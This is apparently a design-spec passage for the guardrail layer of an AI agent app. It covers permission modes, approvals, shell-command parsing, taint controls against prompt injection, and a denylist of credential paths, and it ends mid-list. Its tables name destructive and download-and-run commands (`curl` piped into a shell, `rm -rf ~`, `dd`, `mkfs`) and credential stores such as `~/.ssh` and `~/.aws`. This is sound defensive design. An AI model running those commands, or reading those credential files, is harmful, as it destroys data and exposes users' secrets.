# L09 — Guardrails, permissions and approvals

## 1. Purpose and scope

L09 decides, for every tool call, whether it is **allowed**, must be **asked**, or is **denied**,
and owns everything that bounds what an agent can cause: permission modes, agent flags
(`AgentPermissions`), integration grants (`AgentToolGrant`), user rules, approvals, directory scope,
process sandbox, network egress, loop limits, budgets, capped mode for unattended runs, taint and
persistent prompt-injection controls, the kill switch and the audit trail.

Not in scope (referenced): tool declarations and execution (L08); run states, holds, steer and
recovery (L06); secret storage, redaction, SSRF guard and Electron hardening (L03); per-runtime
enforcement of CLI agents (L05 enforcement matrix, summarised in §5.18); cost ledger (L21); browser
and desktop action classification (L23); device authentication (L24); inbox rows and notifications
(L25); the storage of agent fields (L10).

Screens served: agent editor **Permissions**, **Tools** and **Storage** sections and the agent Home
Settings tab (`docs/spec/05-agents.md`), composer permission menu and decision blocks
(`docs/spec/04-chat.md`), inbox "Needs you" (`docs/spec/14-inbox-onboarding.md`), Settings →
General "Default permission mode", Reports budget card, status bar (kill switch, L22).

## 2. Data model

Owned elsewhere and read here: `agents.permission_mode`, `can_send_messages`, `can_spend_money`,
`can_delete_files`, `can_publish`, `audience`, `output_dir`, `restrict_to_output_dir`,
`agent_extra_dirs`, `agent_tool_grants(agent_id, integration_id, access, requires_approval)` (L10);
`conversations.permission_mode` and run fields `initiating_principal`, `instruction_source`,
`unattended` (L06). Tables owned by L09:

### 2.1 `guardrail_rules`

| Column               | Type    | Null | Default | Notes                                                |
| -------------------- | ------- | ---- | ------- | ---------------------------------------------------- |
| `id`                 | TEXT    | no   | —       | PK `rul_…`                                           |
| `agent_id`           | TEXT    | yes  | NULL    | FK `agents.id` ON DELETE CASCADE; NULL = every agent |
| `effect`             | TEXT    | no   | —       | `allow` \| `ask`                                     |
| `matcher`            | TEXT    | no   | —       | JSON, §5.7                                           |
| `tool_name`          | TEXT    | yes  | NULL    | Only for matcher kind `tool`                         |
| `applies_unattended` | INTEGER | no   | 0       | Allow rules only; set only from Settings (§5.14)     |
| `source`             | TEXT    | no   | —       | `approval` \| `settings`                             |
| `approval_id`        | TEXT    | yes  | NULL    | FK `approvals.id`                                    |
| `created_by`         | TEXT    | no   | —       | Principal                                            |
| `enabled`            | INTEGER | no   | 1       |                                                      |
| `match_count`        | INTEGER | no   | 0       |                                                      |
| `last_matched_at`    | INTEGER | yes  | NULL    |                                                      |
| `created_at`         | INTEGER | no   | —       |                                                      |

Index `(enabled, agent_id)`. Max 500 rows (`rule.limit_reached`).

### 2.2 `approvals`

| Column              | Type    | Null | Default   | Notes                                                         |
| ------------------- | ------- | ---- | --------- | ------------------------------------------------------------- |
| `id`                | TEXT    | no   | —         | PK `apr_…`; also the `decision` block id                      |
| `kind`              | TEXT    | no   | —         | `tool` \| `limit` \| `budget` \| `egress`                     |
| `run_id`            | TEXT    | no   | —         | FK. Index                                                     |
| `session_id`        | TEXT    | no   | —         | FK                                                            |
| `conversation_id`   | TEXT    | no   | —         | FK                                                            |
| `message_id`        | TEXT    | yes  | NULL      | Message holding the decision block                            |
| `step_id`           | TEXT    | yes  | NULL      | FK `tool_calls.step_id` for kind `tool`                       |
| `agent_id`          | TEXT    | no   | —         |                                                               |
| `tool_name`         | TEXT    | yes  | NULL      |                                                               |
| `classes`           | TEXT    | no   | `'[]'`    | JSON                                                          |
| `reason_codes`      | TEXT    | no   | —         | JSON array, §5.2                                              |
| `target`            | TEXT    | yes  | NULL      | Redacted, ≤ 512 chars                                         |
| `details`           | TEXT    | no   | —         | JSON `[{ labelKey, value }]`                                  |
| `always_offered`    | INTEGER | no   | —         |                                                               |
| `proposed_rule`     | TEXT    | yes  | NULL      | JSON rule shown on the card                                   |
| `unattended`        | INTEGER | no   | 0         |                                                               |
| `state`             | TEXT    | no   | `pending` | §4.1                                                          |
| `requested_at`      | INTEGER | no   | —         |                                                               |
| `expires_at`        | INTEGER | no   | —         |                                                               |
| `answered_at`       | INTEGER | yes  | NULL      |                                                               |
| `answered_by`       | TEXT    | yes  | NULL      | Principal                                                     |
| `answer`            | TEXT    | yes  | NULL      | `allow-once` \| `always-allow` \| `deny`                      |
| `resolution_reason` | TEXT    | yes  | NULL      | `answered` `expired` `superseded` `run_stopped` `kill_switch` |
| `rule_id`           | TEXT    | yes  | NULL      | Rule created by `always-allow`                                |
| `inbox_item_id`     | TEXT    | yes  | NULL      | L25                                                           |

Indexes: `(state, expires_at)`, `(session_id, state)`, `(run_id)`.

### 2.3 Other tables

| Table                   | Columns (type, null)                                                                                                                                                                                                                                                                                                         | Keys / indexes                              | Purpose                   |
| ----------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------- | ------------------------- |
| `guardrail_decisions`   | `id` INTEGER PK AUTOINCREMENT; `at` INTEGER; `run_id` TEXT; `step_id` TEXT null; `agent_id` TEXT; `principal` TEXT; `tool_name` TEXT; `classes` TEXT; `effective_mode` TEXT; `tainted` INTEGER; `unattended` INTEGER; `decision` TEXT; `reason_codes` TEXT; `rule_id` TEXT null; `approval_id` TEXT null; `args_digest` TEXT | idx `(at)`, `(run_id)`                      | Audit (§5.17)             |
| `session_taint`         | `session_id` TEXT PK FK; `tainted_at` INTEGER; `sources` TEXT (JSON ≤ 50 `{kind, ref, origin, at}`)                                                                                                                                                                                                                          | —                                           | §5.15                     |
| `run_hosts`             | `run_id` TEXT; `host` TEXT; `kind` TEXT (`seen` \| `fetched_clean`); `at` INTEGER                                                                                                                                                                                                                                            | PK `(run_id, host)`                         | Egress-after-taint        |
| `guardrail_first_use`   | `agent_id` TEXT; `tool_name` TEXT; `class` TEXT; `approval_id` TEXT; `at` INTEGER                                                                                                                                                                                                                                            | PK `(agent_id, tool_name, class)`           | §5.5                      |
| `guardrail_recipients`  | `agent_id` TEXT; `account_id` TEXT; `recipient_hash` TEXT; `first_at` INTEGER; `count` INTEGER                                                                                                                                                                                                                               | PK `(agent_id, account_id, recipient_hash)` | "new recipient" check     |
| `egress_hosts`          | `id` INTEGER PK; `host` TEXT; `scope` TEXT (`global` \| `agent` \| `repo`); `scope_id` TEXT null; `source` TEXT (`default` \| `user` \| `approval`); `created_at` INTEGER                                                                                                                                                    | UNIQUE `(host, scope, scope_id)`; max 500   | §5.11                     |
| `budget_limits`         | `id` TEXT PK `bud_…`; `scope` TEXT (`run` \| `agent_day` \| `workspace_month`); `agent_id` TEXT null; `limit_micro_usd` INTEGER null (null = off); `updated_at` INTEGER                                                                                                                                                      | UNIQUE `(scope, agent_id)`                  | §5.13                     |
| `run_budget_extensions` | `run_id` TEXT PK; `extra_micro_usd` INTEGER                                                                                                                                                                                                                                                                                  | —                                           | Budget raised for one run |
| `guardrail_state`       | `id` INTEGER PK CHECK (id = 1); `kill_engaged` INTEGER; `engaged_at` INTEGER null; `engaged_by` TEXT null; `allow_unsandboxed` INTEGER                                                                                                                                                                                       | —                                           | §5.16, §5.10              |

Settings keys (L26, with defaults and ranges in §5.12–§5.14): `guardrails.limits.*`,
`guardrails.approvalExpiry.*`, `guardrails.denylistExtra[]`, `guardrails.auditRetentionDays`.

## 3. Contract

### 3.1 Queries

| Name                     | Input                                       | Output                                                                              | Principal      | Errors               |
| ------------------------ | ------------------------------------------- | ----------------------------------------------------------------------------------- | -------------- | -------------------- |
| `guardrails.state`       | `{}`                                        | `{ killSwitch, sandbox: { target, status }[], allowUnsandboxed, limits, expiries }` | remote-allowed | —                    |
| `guardrails.rules`       | `{ agentId?, cursor? }`                     | Page of `RuleView` (matcher + translated preview params)                            | remote-allowed | —                    |
| `guardrails.egress`      | `{ scope?, scopeId?, cursor? }`             | Page of hosts                                                                       | remote-allowed | —                    |
| `guardrails.budgets`     | `{ agentId? }`                              | limits + spent per scope (from L21)                                                 | remote-allowed | —                    |
| `guardrails.enforcement` | `{ agentId }`                               | per guarantee: `enforced` \| `partial` \| `not-enforced` + reason key (§5.18)       | remote-allowed | `agent.not_found`    |
| `guardrails.explain`     | `{ sessionId, toolName, args }`             | `{ decision, reasons, ruleId?, alwaysOffered, proposedRule? }` (dry run)            | local-only     | `tool.not_found`     |
| `guardrails.audit`       | `{ runId?, agentId?, from?, to?, cursor? }` | Page of decision rows                                                               | local-only     | —                    |
| `approvals.list`         | `{ state?='pending', sessionId?, cursor? }` | Page of `ApprovalView`                                                              | remote-allowed | —                    |
| `approvals.get`          | `{ approvalId }`                            | `ApprovalView`                                                                      | remote-allowed | `approval.not_found` |

### 3.2 Commands

| Name                                                  | Input                                                 | Output                                             | Principal                                                | Errors                                                                                                                                                       |
| ----------------------------------------------------- | ----------------------------------------------------- | -------------------------------------------------- | -------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `approvals.answer`                                    | `{ approvalId, answer, ruleEdit? }`                   | `ApprovalView`                                     | remote-allowed; `always-allow` and `ruleEdit` local-only | `approval.not_found`, `approval.already_resolved`, `approval.expired`, `approval.forbidden_principal`, `approval.always_not_offered`, `rule.invalid_matcher` |
| `approvals.retry`                                     | `{ approvalId }` (expired)                            | new `ApprovalView`; run back to `waiting_approval` | remote-allowed                                           | `approval.not_expired`                                                                                                                                       |
| `approvals.continueWithout`                           | `{ approvalId }` (expired)                            | `{ ok }`; denial delivered, run resumes            | remote-allowed                                           | `approval.not_expired`                                                                                                                                       |
| `guardrails.createRule` / `updateRule` / `deleteRule` | rule fields                                           | `RuleView` / `{ ok }`                              | local-only                                               | `rule.invalid_matcher`, `rule.too_broad`, `rule.limit_reached`                                                                                               |
| `guardrails.addEgressHost` / `removeEgressHost`       | `{ host, scope, scopeId? }`                           | `{ ok }`                                           | local-only                                               | `egress.invalid_host`, `egress.limit_reached`                                                                                                                |
| `guardrails.setBudget`                                | `{ scope, agentId?, limitMicroUsd \| null }`          | budgets                                            | local-only                                               | `budget.out_of_range`                                                                                                                                        |
| `guardrails.extendRunBudget`                          | `{ runId, extraMicroUsd }` (≤ the run limit per call) | `{ ok }`                                           | remote-allowed                                           | `budget.out_of_range`                                                                                                                                        |
| `guardrails.setLimits`                                | partial limits                                        | limits                                             | local-only                                               | `limit.out_of_range`                                                                                                                                         |
| `guardrails.setAllowUnsandboxed`                      | `{ value }`                                           | state                                              | local-only                                               | —                                                                                                                                                            |
| `guardrails.engageKillSwitch`                         | `{}`                                                  | state                                              | remote-allowed                                           | —                                                                                                                                                            |
| `guardrails.releaseKillSwitch`                        | `{ confirm: true }`                                   | state                                              | local-only                                               | —                                                                                                                                                            |

Permission widening through L10/L06 commands (`agents.update` turning a flag on, raising `mode`,
widening `audience` or a grant; `sessions.setPermissionMode` raising the mode) is **local-only**;
narrowing is remote-allowed (Open contract additions 3–4).

### 3.3 Streams

None of its own: approvals reach clients through `sessions.events` (decision blocks), the change
feed (topics `inbox`, `conversation:<id>`, `guardrails`) and L25 notifications.

### 3.4 Events

Emitted: `approval.requested`, `approval.resolved`, `approval.expired`, `rule.created`,
`rule.updated`, `rule.deleted`, `session.tainted`, `egress.blocked`, `limit.reached`,
`budget.exceeded`, `guardrails.kill_engaged`, `guardrails.kill_released`, `guardrail.denied`
(audit only). Consumed: `tool.requested` (through the `Guardrails.decide` port), `run.stopped`,
`session.message_sent` (supersede), `usage.recorded` (L21), `agent.updated`,
`integration.grant_changed`, `settings.changed` (cache invalidation).

## 4. State machines

### 4.1 Approval

| State     | Event                                             | Next                                                    | Who may trigger        |
| --------- | ------------------------------------------------- | ------------------------------------------------------- | ---------------------- |
| `pending` | answer `allow-once`                               | `allowed`                                               | local-desktop, device  |
| `pending` | answer `always-allow` (only if `always_offered`)  | `allowed` + rule created                                | local-desktop          |
| `pending` | answer `deny`                                     | `denied`                                                | local-desktop, device  |
| `pending` | now ≥ `expires_at`                                | `expired`                                               | system                 |
| `pending` | new user message in the conversation (steer, L06) | `cancelled` (`superseded`)                              | local-desktop, device  |
| `pending` | run stopped / archived                            | `cancelled` (`run_stopped`)                             | user, system           |
| `pending` | kill switch engaged                               | `cancelled` (`kill_switch`)                             | any engaging principal |
| `expired` | `approvals.retry`                                 | `cancelled`; a new `pending` approval for the same call | local-desktop, device  |
| `expired` | `approvals.continueWithout`                       | stays `expired`; run resumes with the denial            | local-desktop, device  |

`allowed`, `denied`, `cancelled` are terminal. The answer is applied with
`UPDATE approvals SET … WHERE id = ? AND state = 'pending'`; zero rows → `approval.already_resolved`
(first answer wins across desktop and devices). Pending approvals survive restarts; at boot every
`pending` row past `expires_at` becomes `expired`. The 5-second "Undo" in the UI is client-side: the
client sends the answer after 5 s, or immediately when the window closes.

### 4.2 Kill switch

| State     | Event                                                                 | Next      | Who                         |
| --------- | --------------------------------------------------------------------- | --------- | --------------------------- |
| `off`     | engage (button, tray, global shortcut, `guardrails.engageKillSwitch`) | `engaged` | local-desktop, device, main |
| `engaged` | release with confirmation                                             | `off`     | local-desktop only          |

The state is persisted; a restart keeps it `engaged`.

### 4.3 Session taint

| State     | Event                                                  | Next                        | Who    |
| --------- | ------------------------------------------------------ | --------------------------- | ------ |
| `clean`   | untrusted content enters model-visible context (§5.15) | `tainted`                   | system |
| `tainted` | more untrusted content                                 | `tainted` (source appended) | system |
| `tainted` | `/clear` or "Clear conversation" (new context)         | `clean`                     | user   |

Compaction does not clean. A fork, a worker or a delegated child of a tainted session starts
`tainted`; a tainted child's result taints its parent.

## 5. Rules and limits

### 5.1 Inputs and effective mode

`decide(call)` receives: the tool and its effective classes and persistence (L08 §5.3), canonical
args, target paths (realpathed), target hosts, recipients, the run context (agent, conversation,
runtime, `initiating_principal`, `instruction_source`, `unattended`, session taint, seen hosts),
`AgentPermissions`, the agent's grants, enabled rules, scope roots, limits and the kill switch.

Mode order: `plan` < `ask` < `auto-edit` < `full-access`. **Effective mode** =
`min(conversation mode, cap)` where the conversation mode is `ComposerSettings.permissionMode`
(initialised from the agent's `permissions.mode`, itself initialised from Settings
`permissionMode`, default `ask`), and the cap is the lowest of: `auto-edit` for unattended runs
(§5.14), `ask` for external-instruction runs (§5.6), the parent's effective mode for delegated runs,
and the highest mode the runtime offers (§5.18).

### 5.2 Decision algorithm

Evaluated in order; the first step that yields `deny` ends evaluation; `ask` reasons accumulate.

| #   | Check                                                                                                                                                         | Outcome     | Reason code               | Always allow offered               |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------- | ------------------------- | ---------------------------------- |
| 0   | Kill switch engaged                                                                                                                                           | deny        | `killed`                  | —                                  |
| 1   | Tool not exposed: disabled, grant `off`, account not permitted for the agent, OAuth scope not granted, removed by external-instruction restrictions (§5.6)    | deny        | `not_exposed`             | —                                  |
| 2   | Any target path on the denylist (§5.9)                                                                                                                        | deny        | `denylisted_path`         | —                                  |
| 3   | Write/delete target outside write roots with `restrictToOutputDir` on                                                                                         | deny        | `outside_scope`           | —                                  |
| 4   | Agent flag off for a class present (`send`, `spend`, `delete`, `publish`)                                                                                     | deny        | `flag_<class>`            | —                                  |
| 5   | Grant `read` and a class outside `{read, network}`                                                                                                            | deny        | `grant_read_only`         | —                                  |
| 6   | Write into `outputDir` while the agent's storage is at its limit                                                                                              | deny        | `storage_full`            | —                                  |
| 7   | Base table (§5.3) gives `deny` for any class                                                                                                                  | deny        | `mode_<mode>`             | —                                  |
| 8   | A user `ask` rule matches                                                                                                                                     | ask         | `rule_ask`                | no                                 |
| 9   | Grant has `requiresApproval` and a class outside `{read, network}`                                                                                            | ask         | `grant_requires_approval` | no                                 |
| 10  | Class `spend` present                                                                                                                                         | ask         | `spend`                   | no                                 |
| 11  | Session tainted and a class in `{execute, send, spend, delete, publish, computer}` (execute exempt when §5.10 sandbox is active with the default egress list) | ask         | `tainted_sensitive`       | no                                 |
| 12  | Session tainted and the tool has `persistence`                                                                                                                | ask         | `tainted_persistent`      | no                                 |
| 13  | `remember` with `scope: workspace`                                                                                                                            | ask         | `workspace_memory`        | no                                 |
| 14  | Persistence `routine`, or a write to an instruction file (§5.15) in a mode below `full-access`                                                                | ask         | `persistent_instructions` | no                                 |
| 15  | Read of a sensitive file (`.env`, `.env.*` except `.env.example`, `*.pem`, `*.key`, `id_*`)                                                                   | ask         | `sensitive_file`          | yes (path rule)                    |
| 16  | Unusual (§5.5): new recipient                                                                                                                                 | ask         | `new_recipient`           | yes (recipient rule)               |
| 17  | Unusual: delete of > 50 entries, or `rm -r`/`delete_path recursive` of a directory with > 50 entries                                                          | ask         | `bulk_delete`             | no                                 |
| 18  | Unusual: command matches the dangerous-pattern table (§5.7.4)                                                                                                 | ask         | `dangerous_command`       | no                                 |
| 19  | Unattended and a class in `{execute, send, spend, delete, publish, computer}`, unless an allow rule with `applies_unattended` matches                         | ask         | `unattended_sensitive`    | no                                 |
| 20  | Tainted run fetching a host not in `run_hosts`, the egress list or the integration's own hosts                                                                | ask         | `tainted_new_host`        | yes (host rule)                    |
| —   | If any ask reason so far → **ask**                                                                                                                            |             |                           | yes only if every reason offers it |
| 21  | A user `allow` rule matches (and the command is not opaque, §5.7)                                                                                             | allow       | `rule_allow`              | —                                  |
| 22  | First use of `send`, `delete`, `publish` or `computer` by this agent and tool (no row in `guardrail_first_use`)                                               | ask         | `first_use`               | yes                                |
| 23  | Base table (§5.3), strictest cell across the call's classes                                                                                                   | allow / ask | `mode_<mode>`             | yes                                |

### 5.3 Base table: effective mode × class

| Class (and location)                                                        | `plan` | `ask` | `auto-edit` | `full-access`                                  |
| --------------------------------------------------------------------------- | ------ | ----- | ----------- | ---------------------------------------------- |
| no class (inert UI, `tool_search`, `delegate`, `channel_*`)                 | allow  | allow | allow       | allow                                          |
| `read`, inside read roots                                                   | allow  | allow | allow       | allow                                          |
| `read`, outside read roots                                                  | ask    | ask   | ask         | allow                                          |
| `network` with only `read` (fetch, search, integration reads)               | allow  | allow | allow       | allow                                          |
| `write`, inside write roots (files, Koda records)                           | deny   | ask   | allow       | allow                                          |
| `write`, outside write roots (`restrictToOutputDir` off)                    | deny   | ask   | ask         | allow                                          |
| `write` + `network` (changes something off this machine)                    | deny   | ask   | ask         | allow                                          |
| `execute` (a shell command classified read-only by §5.7.3 counts as `read`) | deny   | ask   | ask         | allow                                          |
| `send`                                                                      | deny   | ask   | ask         | allow                                          |
| `spend`                                                                     | deny   | ask   | ask         | ask                                            |
| `delete`                                                                    | deny   | ask   | ask         | allow                                          |
| `publish`                                                                   | deny   | ask   | ask         | allow                                          |
| `computer`                                                                  | deny   | ask   | ask         | allow (L23 asks once per computer-use session) |

Strictness is `deny` > `ask` > `allow`. This table matches the copy the UI already shows: Ask first
"reads freely and asks before every change or action"; Auto-edit "edits files and drafts on its own;
asks before anything outside the workspace" and "asks before running commands"; Full access "runs
commands and acts in connected apps without asking"; Plan only "never changes anything".

### 5.4 Integration grants (`AgentToolGrant`)

| Field                                    | Meaning                                                                                                                                                                                  |
| ---------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `integrationId`                          | An `int_…` integration or an `mcp_…` server. Forge tools (L08 git/forge table, except local `git_*`) belong to the GitHub/GitLab integration of the repo's remote. No grant row = `off`. |
| `access: 'off'`                          | None of the integration's tools are exposed (step 1).                                                                                                                                    |
| `access: 'read'`                         | Only tools whose effective classes are within `{read, network}` are exposed; others are denied (step 5).                                                                                 |
| `access: 'write'`                        | All of its tools are exposed; the base table and flags decide.                                                                                                                           |
| `requiresApproval` ("Ask before acting") | Every call with a class outside `{read, network}` asks, in every mode, and cannot be turned into an allow rule (step 9). Reads stay free.                                                |

An integration account is usable only if `IntegrationAccount.agentIds` contains the agent; a call
names an account or uses the default one. Tools requiring an OAuth scope that is not `granted` are
not exposed.

### 5.5 Agent flags (`AgentPermissions`)

| Field             | Meaning                                                                                                                                                                                                                                                                                                                                                                                                                                               | Default (L10)                     |
| ----------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------- |
| `mode`            | The agent's default permission mode; new conversations copy it into `ComposerSettings.permissionMode`.                                                                                                                                                                                                                                                                                                                                                | Settings `permissionMode` (`ask`) |
| `canSendMessages` | Enables class `send`: anything that reaches a person other than the user — email, chat posts, PR/issue comments and reviews, created issues and PRs, browser form submissions L23 classifies as send. Koda-internal messages (chat replies, channel posts between agents, task comments, inbox) are not `send`.                                                                                                                                       | false                             |
| `canSpendMoney`   | Enables class `spend`: tools that create a charge outside Koda's own model usage — integration tools annotated `spend` in the L16 catalogue (purchases, subscriptions, paid jobs, ads, paid cloud resources) and browser checkout submissions classified by L23. Model tokens and per-request provider tool fees are **not** `spend`; budgets (§5.13) govern them. Even when on, every `spend` call asks (step 10) and Always allow is never offered. | false                             |
| `canDeleteFiles`  | Enables class `delete`: `delete_path`, forced pushes, branch deletion, integration deletes of records, messages or files.                                                                                                                                                                                                                                                                                                                             | false                             |
| `canPublish`      | Enables class `publish`: merging PRs, pushing to a default or protected branch, tags and releases, deploy tools, making a file, page or link public.                                                                                                                                                                                                                                                                                                  | false                             |
| `audience`        | Who may give this agent instructions (§5.6).                                                                                                                                                                                                                                                                                                                                                                                                          | `only-me`                         |

A flag that is off denies the class in every mode and hides tools whose declared classes include it.
A flag that is on lets the base table decide, plus two checks the UI promises ("Koda still asks you
before the first time and whenever something looks unusual"): **first use** (step 22, once per agent
× tool × class, recorded on the first `allowed` answer) and **unusual** (steps 16–18: a recipient
never used by this agent on this account, bulk deletes, dangerous commands).

### 5.6 Audience and instruction source

Every run records `instruction_source`: `owner` (the user typed it, or an automation/routine the
user wrote fired), `agent` (another agent delegated, assigned in a channel or @mentioned it), or
`external` (the instruction text was authored by a third party: a Slack message or email addressed
to the agent, a webhook whose automation forwards the payload as the request, L18).

| `audience`  | Accepts `owner` | Accepts `agent`                                                  | Accepts `external`               |
| ----------- | --------------- | ---------------------------------------------------------------- | -------------------------------- |
| `only-me`   | yes             | no (`delegate` and `channel_assign` to it are denied `audience`) | no (event dropped, recorded)     |
| `workspace` | yes             | yes                                                              | no                               |
| `anyone`    | yes             | yes                                                              | yes, with the restrictions below |

External-instruction runs: effective mode capped at `ask`; tainted from the start; not exposed:
memory tools, `knowledge_search`, skill writes, routine tools, delegation, `request_secret`,
`browser_fill_secret`, `computer`, every integration tool except the delivering account's read and
reply tools; file roots reduced to `outputDir` (extra dirs and worktrees dropped); no memory or
knowledge is loaded into context (L07). This makes "It never sees your private data" true. Koda has
no hosted share links; "anyone" means anyone who can message the agent through a connected app.

Principals map to sources as: `local-desktop` and `device:*` → `owner`; `system` firing an
automation/routine → `owner`; `agent:*` → `agent`; `webhook:*` → `owner` (payload is data, tainted)
unless the automation marks the payload as the request → `external`. `host:*` relays the original
principal.

### 5.7 User rules

#### 5.7.1 Matchers

| Kind        | JSON                                                       | Applies to                                                           |
| ----------- | ---------------------------------------------------------- | -------------------------------------------------------------------- |
| `command`   | `{ kind, program, args: string[], rest: 'any' \| 'none' }` | `shell` (each simple command)                                        |
| `path`      | `{ kind, glob, access: 'read' \| 'write' }`                | file tools, read-only shell path args                                |
| `host`      | `{ kind, host }` (exact, or `*.example.com`)               | `web_fetch`, `browser_open`, block resolution, sandbox egress        |
| `recipient` | `{ kind, integrationId, accountId, target }`               | `send` tools of that integration                                     |
| `tool`      | `{ kind }` + `tool_name`                                   | one tool, any arguments; refused for `shell` and dynamic-class tools |

Ask wins: any matching `ask` rule asks, whatever allow rules say. Rules scoped to an agent and
global rules are evaluated together. `rule.too_broad` refuses: host `*`, path globs covering `/`,
`~`, or a drive root, and `command` rules with `rest: 'any'` for wrapper programs (`sudo env xargs
nice nohup timeout time watch npx bunx pnpm(dlx) uvx sh bash zsh fish pwsh powershell python node
perl ruby deno bun`).

"Always allow" proposes the narrowest rule: `command` → program + first positional argument with
`rest: 'any'` (`npm test …`, `git commit …`; wrappers get the full argv with `rest: 'none'`);
file write → `path` glob of the target's directory (`dir/**`); send → `recipient`; fetch → `host`;
other tools → `tool`. The proposal is shown on the card and editable from Settings.

#### 5.7.2 Command parsing (never substrings)

The `guardrails/argv` parser handles the POSIX subset: simple commands, pipelines (`|`), lists
(`;`, `&&`, `||`, `&`), redirections (`>`, `>>`, `<`, `2>`, `2>&1`, `&>`), single and double quotes,
backslash escapes, and leading `NAME=value` assignments. A command line is **opaque** if it contains
command substitution (`$(…)`, backticks), process substitution, here-documents, subshells or
groups (`( )`, `{ }`), function definitions, `eval`, `exec`, `source`, `.`, a variable or glob in
program position, `sh|bash|zsh -c`, or an assignment to `PATH LD_* DYLD_* NODE_OPTIONS PYTHONPATH
BASH_ENV ENV PROMPT_COMMAND IFS GIT_*`. Windows PowerShell lines are parsed only when they contain
none of ``; | & $ ( ) @ { } ` `` outside quotes; otherwise opaque.

Matching: `argv[0]` must equal the rule's `program` (a bare name matches only bare names; a path
matches only that exact realpath); `argv[1..n]` must equal `args` token by token; `rest` decides
whether more tokens may follow. A line is allowed by rules only if it is not opaque, **every**
simple command matches an allow rule, no ask rule matches any of them, and every redirection target
is inside write roots. So `npm test; rm -rf ~` never matches `npm test`.

#### 5.7.3 Read-only command classification

When the sandbox (§5.10) is active, a non-opaque line with no output redirection (other than to
`/dev/null`) whose every simple command is in this table is classified `read` instead of `execute`;
its path arguments are checked against read roots and the denylist like `read_file`.

| Program                                                                                                                                | Forbidden arguments                                                                                                                                                                    |
| -------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `ls pwd cat head wc file stat du df which tree basename dirname realpath sha256sum md5sum cmp diff uniq echo printf date uname whoami` | none                                                                                                                                                                                   |
| `tail`                                                                                                                                 | `-f`, `-F`, `--follow`                                                                                                                                                                 |
| `sort`                                                                                                                                 | `-o`, `--output`                                                                                                                                                                       |
| `grep rg`                                                                                                                              | `--pre`                                                                                                                                                                                |
| `find`                                                                                                                                 | `-exec -execdir -ok -okdir -delete -fprint -fprint0 -fprintf -fls`                                                                                                                     |
| `jq`                                                                                                                                   | `--rawfile`, `--slurpfile` outside read roots                                                                                                                                          |
| `git`                                                                                                                                  | subcommands other than `status log diff show rev-parse ls-files blame describe`; `branch` and `tag` only with no positional argument or with `-l`/`--list`; `remote` only bare or `-v` |

Without an active sandbox every shell command is `execute`.

#### 5.7.4 Dangerous patterns (step 18)

`rm` with `-r`/`-R`/`--recursive` on a path outside write roots or equal to a root; `git push` with
`--force`/`-f`/`--force-with-lease` or `--delete`/`:branch`; `git reset --hard`; `git clean -f`;
`chmod -R`/`chown -R`; `dd`, `mkfs*`, `diskutil`, `format`; `curl`/`wget` piped into a shell;
`kill -9 -1`; `shutdown`, `reboot`; package publish (`npm publish`, `cargo publish`, `twine upload`,
`gem push`) also adds class `publish`.

### 5.8 Approvals lifecycle

1. `decide` returns `ask` → in one transaction: `approvals` row, `tool_calls.status =
awaiting_approval`, session event `approval.requested`, domain event, audit row.
2. The message projector appends a `decision` block to the current agent message:
   `id = apr_…`; `title`/`description` keys by reason (`approval.title.<kind>`, params `{ tool,
agent }`); `details` = action target, risk classes, why (reason keys), proposed rule, expiry;
   `options` = `allow-once` (recommended), `always-allow` (only if offered), `deny` (danger tone).
   Limit approvals offer `continue`/`stop`; budget approvals offer `extend`/`stop`.
3. L25 creates an `InboxItem` (`kind: 'decision'`, `href` to the message, `source` = conversation
   label or task key, `detail` = one "what will happen" line per detail) and notifies per user
   preferences.
4. The run is `waiting_approval` (L06) once every call of the step is decided or waiting; other
   allowed calls of the step still run. Max 8 pending approvals per run.
5. Answer → `approval.resolved`; `allow-once` runs the call; `always-allow` also inserts the rule
   and a `guardrail_first_use` row; `deny` returns `guardrail.denied` (`user_denied`) to the model.
   The inbox item resolves and the decision block shows `resolvedOptionId`.
6. **Expiry = deny and hold**: the call is denied with `approval_expired`, the run goes to
   `held: approval-expired` (L06) without calling the model again, and the inbox item changes to
   "Approval expired" with **Retry** (`approvals.retry`), **Continue without it**
   (`approvals.continueWithout`) and **Stop**. Nothing is ever auto-allowed.

| Expiry         | Default | Range      |
| -------------- | ------- | ---------- |
| Attended run   | 24 h    | 5 min–7 d  |
| Unattended run | 30 min  | 5 min–24 h |

Devices may answer `allow-once` and `deny`; `always-allow` from a device is refused with
`approval.forbidden_principal` and hidden there. `request_secret` cards are never answerable remotely
(L03).

### 5.9 Directory scope

| Root                                      | Read                    | Write                                              | Source                                                    |
| ----------------------------------------- | ----------------------- | -------------------------------------------------- | --------------------------------------------------------- |
| Agent `outputDir`                         | yes                     | yes                                                | `AgentStorage.outputDir` (default `~/Koda/agents/<slug>`) |
| `extraDirs` with `access: 'read'`         | yes                     | no                                                 | `AgentStorage.extraDirs`                                  |
| `extraDirs` with `access: 'write'`        | yes                     | yes                                                |                                                           |
| Session worktree (coding sessions)        | yes                     | yes                                                | L20                                                       |
| Repository root of that worktree          | yes                     | no (`.git` internals never writable by file tools) | L20                                                       |
| Run temp dir `<dataDir>/tmp/runs/<runId>` | yes                     | yes                                                | deleted 24 h after the run ends                           |
| Loaded skill folders                      | yes (`read_skill_file`) | no                                                 | L12                                                       |

`restrictToOutputDir: true` denies writes outside the write roots (step 3); `false` makes them
`write outside write roots` in the base table. Roots are stored as realpaths; on a host they are
host paths.

**Denylist** (read and write, every mode, every tool and the sandbox profile; the user can add, not
remove): Koda's data directory (`koda.db*`, blobs, vault, logs, trash, jobs, browser profiles) except
the run temp dir; `~/.ssh ~/.gnupg ~/.aws ~/.azure ~/.config/gcloud ~/.kube ~/.docker/config.json
~/.netrc ~/.npmrc ~/.pypirc ~/.git-credentials ~/.config/gh ~/.config/glab-cli ~/.claude
~/.claude.json ~/.codex ~/.config/github-copilot ~/.gemini ~/.local/share/keyrings
~/Library/Keychains`, browser profile directories, `%APPDATA%\Microsoft\Credentials`,
